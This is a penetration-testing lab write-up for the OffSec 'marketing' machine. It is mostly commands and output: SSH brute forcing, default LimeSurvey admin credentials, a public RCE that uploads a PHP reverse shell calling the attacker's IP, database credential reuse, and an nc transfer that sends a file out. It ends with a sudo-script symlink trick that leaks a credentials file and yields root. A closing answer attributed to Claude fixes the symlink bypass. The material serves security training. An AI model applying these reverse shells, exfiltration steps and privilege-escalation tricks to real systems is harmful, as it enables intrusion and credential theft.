## Initial Foothold

Port scan `192.168.197.225`
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 62:36:1a:5c:d3:e3:7b:e1:70:f8:a3:b3:1c:4c:24:38 (RSA)
|   256 ee:25:fc:23:66:05:c0:c1:ec:47:c6:bb:00:c7:4f:53 (ECDSA)
|_  256 83:5c:51:ac:32:e5:3a:21:7c:f6:c2:cd:93:68:58:d8 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: marketing.pg - Digital Marketing for you!
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 80 (web) - normal unsuspecting marketing website. feroxbuster didn't turn up any interesting results

Go to team page, get everyone usernames into a file and cewl the site. Hydra against these usernames and password list on ssh.
```
┌──(kali㉿kali)-[~/offsec/marketing]
└─$ nano users.txt                             
ruby.foster
luis.oconnell
jackie.riggs
alfred.small
denis.mitchel
ruby
foster
luis
oconnell
jackie
riggs
alfred
small
denis
mitchel

┌──(kali㉿kali)-[~/offsec/marketing]
└─$ cewl http://marketing.pg/old/about-us.html -d 4 -m 5 --with-numbers -w  cewl1.txt
CeWL 6.2.1 (More Fixes) Robin Wood (robin@digi.ninja) (https://digi.ninja/)

┌──(kali㉿kali)-[~/offsec/marketing]
└─$ hydra -L users.txt -P cewl1.txt  ssh://192.168.197.225 -V -f -u
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-15 08:20:46
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 4050 login tries (l:15/p:270), ~254 tries per task
[DATA] attacking ssh://192.168.197.225:22/
[ATTEMPT] target 192.168.197.225 - login "ruby.foster" - pass "tumeric" - 1 of 4050 [child 0] (0/0)
[ATTEMPT] target 192.168.197.225 - login "luis.oconnell" - pass "tumeric" - 2 of 4050 [child 1] (0/0)
[ATTEMPT] target 192.168.197.225 - login "jackie.riggs" - pass "tumeric" - 3 of 4050 [child 2] (0/0)
[ATTEMPT] target 192.168.197.225 - login "alfred.small" - pass "tumeric" - 4 of 4050 [child 3] (0/0)
[ATTEMPT] target 192.168.197.225 - login "denis.mitchel" - pass "tumeric" - 5 of 4050 [child 4] (0/0)
```

Failed to login at ssh. From feroxbuster, we notice a /old/ directory existed which is just a clone of the original site. Going towards there and reading the page source, we find a subdomain
```
 <div class="item">
              <div class="service-item">
                <div class="icon">
                  <img src="assets/images/service-icon-02.png" alt="">
                </div>
                <h4>Surveys</h4>
                <p>
In order to better understand the wishes of your target group, we provide surveys <a href="//customers-survey.marketing.pg">here</a></p>
              </div>
            </div>

```

We add this subdomain to /etc/hosts and head towards it. The page is a limesurvey page. Using feroxbuster on this subdomain, we get redirected to 
`http://customers-survey.marketing.pg/index.php/admin/authentication/sa/login` by clicking on the admin directory
```
┌──(kali㉿kali)-[~/offsec/marketing]
└─$ feroxbuster -u http://customers-survey.marketing.pg/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x "txt,html,php,jsp,asp,aspx,zip,odt" -k
404      GET        9l       31w      291c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      294c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       28w      347c http://customers-survey.marketing.pg/themes => http://customers-survey.marketing.pg/themes/
200      GET      173l      558w     7981c http://customers-survey.marketing.pg/tmp/assets/3769d3ce/template-core.js
200      GET       27l      109w      785c http://customers-survey.marketing.pg/tmp/assets/2b0a8717/css/survey-list.css
200      GET        1l       42w     1466c http://customers-survey.marketing.pg/tmp/assets/ffef1f3a/plugins/bootstrapconfirm/bootstrapconfirm.min.js
200      GET        6l       19w      199c http://customers-survey.marketing.pg/tmp/assets/2d5e7ec1/nojs.js
200      GET        6l      458w    39680c http://customers-survey.marketing.pg/tmp/assets/ffef1f3a/bootstrap.min.js
200      GET      337l      868w     9534c http://customers-survey.marketing.pg/tmp/assets/3769d3ce/awesome-bootstrap-checkbox/awesome-bootstrap-checkbox.css
200      GET        1l       51w     1442c http://customers-survey.marketing.pg/tmp/assets/ffef1f3a/yiistrap.min.css
200      GET      184l      390w     4556c http://customers-survey.marketing.pg/tmp/assets/2b0a8717/css/noTablesOnMobile.css
200      GET     1769l     5415w    56668c http://customers-survey.marketing.pg/tmp/assets/59b473c2/pjax.js
200      GET     3736l    16477w   139961c http://customers-survey.marketing.pg/tmp/assets/fdf6b25d/em_javascript.js
301      GET        9l       28w      346c http://customers-survey.marketing.pg/admin => http://customers-survey.marketing.pg/admin/
200      GET       12l       20w      255c http://customers-survey.marketing.pg/tmp/assets/2b0a8717/
301      GET        9l       28w      348c http://customers-survey.marketing.pg/modules => http://customers-survey.marketing.pg/modules/
301      GET        9l       28w      347c http://customers-survey.marketing.pg/assets => http://customers-survey.marketing.pg/assets/
301      GET        9l       28w      347c http://customers-survey.marketing.pg/upload => http://customers-survey.marketing.pg/upload/
301      GET        9l       28w      348c http://customers-survey.marketing.pg/plugins => http://customers-survey.marketing.pg/plugins/
301      GET        9l       28w      344c http://customers-survey.marketing.pg/tmp => http://customers-survey.marketing.pg/tmp/
```

We search for limesurvey default creds and try `admin:password`. We login and saw that this site is using LimeSurvey Community Edition Version 5.3.24.

We find an RCE related to LimeSurvery
https://github.com/Y1LD1R1M-1337/Limesurvey-RCE

```
┌──(kali㉿kali)-[~/offsec/marketing]
└─$ git clone https://github.com/Y1LD1R1M-1337/Limesurvey-RCE
Cloning into 'Limesurvey-RCE'...
remote: Enumerating objects: 24, done.
remote: Counting objects: 100% (6/6), done.
remote: Compressing objects: 100% (6/6), done.
remote: Total 24 (delta 2), reused 1 (delta 0), pack-reused 18 (from 1)
Receiving objects: 100% (24/24), 10.00 KiB | 10.00 MiB/s, done.
Resolving deltas: 100% (5/5), done

#change line 64 in exploit.py
filehandle = open("/home/kali/offsec/marketing/Limesurvey-RCE/Y1LD1R1M.zip",mode = "rb") # CHANGE THIS
```

Delete the current Y1LD1R1M.zip. Edit php-rev.php
```
set_time_limit (0);
$VERSION = "1.0";
$ip = '192.168.45.247';  // CHANGE THIS
$port = 4444;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;
```

zip this file with the config.xml into a new Y1LD1R1M.zip. Fire the exploit and catch a reverse shell at port 4444.
```
┌──(kali㉿kali)-[~/offsec/marketing/Limesurvey-RCE]
└─$ python exploit.py http://customers-survey.marketing.pg admin password 80
```

We have mysql running so we need to find the database config.
```
www-data@marketing:/$ ss -ntplu
Netid          State           Recv-Q          Send-Q                   Local Address:Port                      Peer Address:Port          Process          
udp            UNCONN          0               0                        127.0.0.53%lo:53                             0.0.0.0:*                              
tcp            LISTEN          0               4096                     127.0.0.53%lo:53                             0.0.0.0:*                              
tcp            LISTEN          0               128                            0.0.0.0:22                             0.0.0.0:*                              
tcp            LISTEN          0               70                           127.0.0.1:33060                          0.0.0.0:*                              
tcp            LISTEN          0               151                          127.0.0.1:3306                           0.0.0.0:*                              
tcp            LISTEN          0               511                            0.0.0.0:80                             0.0.0.0:*      
```

From google, config file for limesurvey lies in /application/config/config.php
```
www-data@marketing:/var/www/LimeSurvey$ cd application/
www-data@marketing:/var/www/LimeSurvey/application$ cd config
www-data@marketing:/var/www/LimeSurvey/application/config$ ls
config-defaults.php      config-sample-pgsql.php   console.php  index.html    packages.php       security.php     updater_version.php
config-sample-dblib.php  config-sample-sqlsrv.php  email.php    internal.php  questiontypes.php  tcpdf.php        version.php
config-sample-mysql.php  config.php                fonts.php    ldap.php      routes.php         third_party.php
www-data@marketing:/var/www/LimeSurvey/application/config$ cat config.php
<?php if (!defined('BASEPATH')) exit('No direct script access allowed');
/*
| -------------------------------------------------------------------
| DATABASE CONNECTIVITY SETTINGS
| -------------------------------------------------------------------
| This file will contain the settings needed to access your database.
|
| For complete instructions please consult the 'Database Connection'
| page of the User Guide.
|
| -------------------------------------------------------------------
| EXPLANATION OF VARIABLES
| -------------------------------------------------------------------
|
|    'connectionString' Hostname, database, port and database type for 
|     the connection. Driver example: mysql. Currently supported:
|                 mysql, pgsql, mssql, sqlite, oci
|    'username' The username used to connect to the database
|    'password' The password used to connect to the database
|    'tablePrefix' You can add an optional prefix, which will be added
|                 to the table name when using the Active Record class
|
*/
return array(
        'components' => array(
                'db' => array(
                        'connectionString' => 'mysql:host=localhost;port=3306;dbname=limesurvey;',
                        'emulatePrepare' => true,
                        'username' => 'limesurvey_user',
                        'password' => 'EzPwz2022_dev1$$23!!',
                        'charset' => 'utf8mb4',
                        'tablePrefix' => 'lime_',
                ),

                 'session' => array (
                        'sessionName'=>'LS-EYFVWDSAKOIAECZM',
                        // Uncomment the following lines if you need table-based sessions.
                        // Note: Table-based sessions are currently not supported on MSSQL server.
                        // 'class' => 'application.core.web.DbHttpSession',
                        // 'connectionID' => 'db',
                        // 'sessionTableName' => '{{sessions}}',
                 ),

                'urlManager' => array(
                        'urlFormat' => 'path',
                        'rules' => array(
                                // You can add your own rules here
                        ),
                        'showScriptName' => true,
                ),

        ),
        // For security issue : it's better to set runtimePath out of web access
        // Directory must be readable and writable by the webuser
        // 'runtimePath'=>'/var/limesurvey/runtime/'
        // Use the following config variable to set modified optional settings copied from config-defaults.php
        'config'=>array(
        // debug: Set this to 1 if you are looking for errors. If you still get no errors after enabling this
        // then please check your error-logs - either in your hosting provider admin panel or in some /logs directory
        // on your webspace.
        // LimeSurvey developers: Set this to 2 to additionally display STRICT PHP error messages and get full access to standard templates
                'debug'=>0,
                'debugsql'=>0, // Set this to 1 to enanble sql logging, only active when debug = 2
                // Mysql database engine (INNODB|MYISAM):
                 'mysqlEngine' => 'MYISAM'

,               // Update default LimeSurvey config here
        )
);
/* End of file config.php */
/* Location: ./application/config/config.php */www-data@marketing:/var/www/LimeSurvey/application/config$ 
```

We get creds:
`limesurvey_user:EzPwz2022_dev1$$23!!`

```
www-data@marketing:/var/www/LimeSurvey/application/config$ mysql -u limesurvey_user -p -h localhost
Enter password: EzPwz2022_dev1$$23!!
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 93
Server version: 8.0.29-0ubuntu0.20.04.3 (Ubuntu)

Copyright (c) 2000, 2022, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> 
```

Enumerate the database. Nothing
```
mysql> use limesurvey
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables;
+---------------------------------------+
| Tables_in_limesurvey                  |
+---------------------------------------+
| lime_answer_l10ns                     |
| lime_answers                          |
| lime_archived_table_settings          |
| lime_assessments                      |
| lime_asset_version                    |
| lime_boxes                            |
| lime_conditions                       |
| lime_defaultvalue_l10ns               |
| lime_defaultvalues                    |
| lime_expression_errors                |
| lime_failed_login_attempts            |
| lime_group_l10ns                      |
| lime_groups                           |
| lime_label_l10ns                      |
| lime_labels                           |
| lime_labelsets                        |
| lime_map_tutorial_users               |
| lime_message                          |
| lime_notifications                    |
| lime_participant_attribute            |
| lime_participant_attribute_names      |
| lime_participant_attribute_names_lang |
| lime_participant_attribute_values     |
| lime_participant_shares               |
| lime_participants                     |
| lime_permissions                      |
| lime_permissiontemplates              |
| lime_plugin_settings                  |
| lime_plugins                          |
| lime_question_attributes              |
| lime_question_l10ns                   |
| lime_question_themes                  |
| lime_questions                        |
| lime_quota                            |
| lime_quota_languagesettings           |
| lime_quota_members                    |
| lime_saved_control                    |
| lime_sessions                         |
| lime_settings_global                  |
| lime_settings_user                    |
| lime_source_message                   |
| lime_survey_links                     |
| lime_survey_url_parameters            |
| lime_surveymenu                       |
| lime_surveymenu_entries               |
| lime_surveys                          |
| lime_surveys_groups                   |
| lime_surveys_groupsettings            |
| lime_surveys_languagesettings         |
| lime_template_configuration           |
| lime_templates                        |
| lime_tutorial_entries                 |
| lime_tutorial_entry_relation          |
| lime_tutorials                        |
| lime_user_groups                      |
| lime_user_in_groups                   |
| lime_user_in_permissionrole           |
| lime_users                            |
+---------------------------------------+
58 rows in set (0.01 sec)

mysql> select * from lime_users;
+-----+------------+--------------------------------------------------------------+---------------+-----------+------+--------------------+----------------+--------------------+----------------------+-------------+------------+---------------------+---------------------+---------------------+----------------+---------------------------+----------------------------+
| uid | users_name | password                                                     | full_name     | parent_id | lang | email              | htmleditormode | templateeditormode | questionselectormode | one_time_pw | dateformat | last_login          | created             | modified            | validation_key | validation_key_expiration | last_forgot_email_password |
+-----+------------+--------------------------------------------------------------+---------------+-----------+------+--------------------+----------------+--------------------+----------------------+-------------+------------+---------------------+---------------------+---------------------+----------------+---------------------------+----------------------------+
|   1 | admin      | $2y$10$QxdVgZGY9odLkWsUYF7dNOkI.STdeEWnUiUse/9rkI.lg7T3QI5UG | Administrator |         0 | en   | admin@marketing.pg | default        | default            | default              | NULL        |          1 | 2026-12-15 14:06:32 | 2022-07-13 13:55:20 | 2026-12-15 14:06:32 | NULL           | NULL                      | NULL                       |
+-----+------------+--------------------------------------------------------------+---------------+-----------+------+--------------------+----------------+--------------------+----------------------+-------------+------------+---------------------+---------------------+---------------------+----------------+---------------------------+----------------------------+
1 row in set (0.00 sec)
```
The hashed password `$2y$10$QxdVgZGY9odLkWsUYF7dNOkI.STdeEWnUiUse/9rkI.lg7T3QI5UG` is
bcrypt $2*$, Blowfish (Unix) and hashcat mode is 3200.
```
┌──(kali㉿kali)-[~/offsec/marketing]
└─$ hashcat -m 3200 admin.hash /usr/share/wordlists/rockyou.txt
hashcat (v8.0.0) starting
...
...
$2y$10$QxdVgZGY9odLkWsUYF7dNOkI.STdeEWnUiUse/9rkI.lg7T3QI5UG:password 
```

We get back the same password which means nothing. 
```
mysql> use information_schema;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
mysql> show tables;
+---------------------------------------+
| Tables_in_information_schema          |
+---------------------------------------+
| ADMINISTRABLE_ROLE_AUTHORIZATIONS     |
| APPLICABLE_ROLES                      |
| CHARACTER_SETS                        |
...
...
```

Other database is also worthless.
We decide to try to switch user with `EzPwz2022_dev1$$23!!`. Can also try password and their own username.
We get a hit with `t.miller:EzPwz2022_dev1$$23!!`

## Privesc
- `sudo -l` - 
```
[sudo] password for t.miller: 
Matching Defaults entries for t.miller on marketing:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User t.miller may run the following commands on marketing:
    (m.sander) /usr/bin/sync.sh
```
- Check SUID - nothing 
- Check capabilities - nothing


Strange script talking about the difference between notes.txt and the note I have.
```

t.miller@marketing:/tmp$ cat /usr/bin/sync.sh
#! /bin/bash

if [ -z $1 ]; then
    echo "error: note missing"
    exit
fi

note=$1

if [[ "$note" =~ .*m.sander.* ]]; then
    echo "error: forbidden"
    exit
fi

difference=$(diff /home/m.sander/personal/notes.txt $note)

if [[ -z $difference ]]; then
    echo "no update"
    exit
fi

echo "Difference: $difference"

cp $note /home/m.sander/personal/notes.txt

echo "[+] Updated."
```

We found this with linpeas.sh.
```
╔══════════╣ Readable files belonging to root and readable by me but not world readable
-rw-r----- 1 root mlocate 4981603 Jul 13  2022 /var/lib/mlocate/mlocate.db
```

We transfer back to our machine.
On Kali (receiver):
```
nc -lvnp 8080 > mlocate.db  
```
On the target (sender):
```
nc 192.168.45.247 8080 < /var/lib/mlocate/mlocate.db
```

In findings.txt on the 2592 line, we see creds-for-2022.txt.
```
┌──(kali㉿kali)-[~/offsec/marketing/Limesurvey-RCE]
└─$ strings mlocate.db > findings.txt

/home/m.sander/personal
creds-for-2022.txt
notes.txt
```

We try to read the creds file but was forbidden. From the script above, its apparently cause the provided file contained "m.sander" in it.
```
t.miller@marketing:$ sudo -u m.sander /usr/bin/sync.sh /home/m.sander/personal/creds-for-2022.txt
[sudo] password for t.miller: 
error: forbidden
```

We create a symlink instead.
```
ln -s /home/m.sander/personal/creds-for-2022.txt creds
```

```
t.miller@marketing:~$ ln -s /home/m.sander/personal/creds-for-2022.txt creds
t.miller@marketing:~$ sudo -u m.sander /usr/bin/sync.sh creds
Difference: 1,3c1,8
< == NOTES ==
< - remove vhost from website (done)
< - update to newer version (todo)
\ No newline at end of file
---
> slack account:
> michael_sander@gmail.com - pa$$word@123$$4!!
> 
> github:
> michael_sander@gmail.com - EzPwz2022_dev1$$23!!
> 
> gmail:
> michael_sander@gmail.com - EzPwz2022_12345678#!
\ No newline at end of file
[+] Updated.
```

Switch to m.sander. Third password worked. Get root shell.
```
t.miller@marketing:~$ su m.sander
Password: EzPwz2022_12345678#!
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

m.sander@marketing:/home/t.miller$ sudo -l
[sudo] password for m.sander: EzPwz2022_12345678#!
Matching Defaults entries for m.sander on marketing:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User m.sander may run the following commands on marketing:
    (ALL : ALL) ALL

m.sander@marketing:/home/t.miller$ sudo -l
[sudo] password for m.sander: 
Matching Defaults entries for m.sander on marketing:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User m.sander may run the following commands on marketing:
    (ALL : ALL) ALL

m.sander@marketing:/home/t.miller$ sudo -i
root@marketing:~#
```
### Notes
```
t.miller@marketing:/tmp$ ln -s /home/m.sander/personal/creds-for-2022.txt creds  
t.miller@marketing:/tmp$ sudo -u m.sander /usr/bin/sync.sh creds  
diff: creds: Permission denied  
no update  
t.miller@marketing:/tmp$ sudo -u m.sander /usr/bin/sync.sh creds  
diff: creds: Permission denied  
no update
```

this is supposed to work

Claude answer:
That's the symlink protection biting you, not the technique being wrong.

You created the symlink in `/tmp`, which is sticky _and_ world-writable. With `fs.protected_symlinks=1` (default on basically every modern kernel), a process will only follow a symlink in a sticky world-writable directory if the follower owns the symlink, or owns the directory. Your `creds` symlink is owned by `t.miller`, `/tmp` is owned by `root`, and the script runs as `m.sander` — none match, so the kernel refuses to follow it and `diff` gets `EACCES` → `Permission denied`. m.sander never actually reaches the file, hence `no update`.

The fix is to put the symlink somewhere that _isn't_ sticky-and-world-writable. A plain subdirectory you create works, because `mkdir` gives it `0755` (no sticky bit):

bash

```bash
mkdir /tmp/x
ln -s /home/m.sander/personal/creds-for-2022.txt /tmp/x/creds
sudo -u m.sander /usr/bin/sync.sh /tmp/x/creds
```

m.sander can traverse `/tmp/x` (others have `x`), the protection doesn't apply there, so `diff` follows the link as m.sander and reads their own file — leaking it through the diff output.